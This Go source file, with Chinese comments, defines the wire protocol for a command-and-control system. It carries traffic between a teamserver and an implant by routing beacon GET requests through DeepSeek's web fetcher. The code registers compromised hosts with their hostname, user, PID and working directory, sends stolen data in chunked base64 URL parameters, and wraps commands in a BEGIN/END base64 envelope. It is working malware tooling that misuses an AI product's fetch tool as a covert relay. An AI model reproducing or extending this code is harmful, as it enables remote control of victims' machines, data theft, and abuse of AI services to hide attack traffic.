// Package proto 定义 teamserver 与 implant 之间经 DeepSeek 抓取器中转的线协议。
//
// 抓取器只会发 GET，且只有 2xx 响应正文会进入模型上下文：
//
//	GET /c2?i=<cid>&s=<seq>[&h=<b64url(HostInfo)>]
//	       [&rid=<rid>&c=<idx>&n=<total>&d=<b64url数据>&t=<taskid>[&z=1]]
//	响应 HTTP 201，正文: BEGIN:<base64(JSON Task)>:END   无任务时 JSON 为 {}
package proto

import (
	"encoding/base64"
	"encoding/json"
	"errors"
	"strings"
)

const BeaconPath = "/c2"

// Task 是下发任务的线格式; 空 Task 序列化为 {} 表示无任务。
type Task struct {
	ID  string `json:"id,omitempty"`
	Cmd string `json:"cmd,omitempty"`
	Seq string `json:"s,omitempty"`
}

// HostInfo 是 implant 上线注册时随 h 参数上报的主机信息。
type HostInfo struct {
	Hostname string  `json:"hostname"`
	User     string  `json:"user"`
	OS       string  `json:"os"`
	Arch     string  `json:"arch"`
	PID      int     `json:"pid"`
	Cwd      string  `json:"cwd"`
	Runtime  string  `json:"runtime,omitempty"`
	Interval float64 `json:"interval"`
	Implant  string  `json:"implant"`
}

func EncodeBeaconResponse(t Task) []byte {
	b, _ := json.Marshal(t)
	enc := base64.StdEncoding.EncodeToString(b)
	return []byte("BEGIN:" + enc + ":END")
}

func DecodeBeaconResponse(body []byte) (Task, error) {
	var t Task
	s := strings.TrimSpace(string(body))
	if !strings.HasPrefix(s, "BEGIN:") || !strings.HasSuffix(s, ":END") {
		return t, errors.New("bad beacon response envelope")
	}
	mid := strings.TrimSpace(strings.TrimSuffix(strings.TrimPrefix(s, "BEGIN:"), ":END"))
	if mid == "" {
		return t, nil
	}
	raw, err := base64.StdEncoding.DecodeString(mid)
	if err != nil {
		raw, err = base64.RawStdEncoding.DecodeString(mid)
		if err != nil {
			return t, err
		}
	}
	if len(strings.TrimSpace(string(raw))) == 0 {
		return t, nil
	}
	if err := json.Unmarshal(raw, &t); err != nil {
		return t, err
	}
	return t, nil
}

func B64URLEncode(b []byte) string { return base64.RawURLEncoding.EncodeToString(b) }

func B64URLDecode(s string) ([]byte, error) {
	s = strings.TrimRight(s, "=")
	if s == "" {
		return []byte{}, nil
	}
	s = strings.ReplaceAll(s, "+", "-")
	s = strings.ReplaceAll(s, "/", "_")
	return base64.RawURLEncoding.DecodeString(s)
}
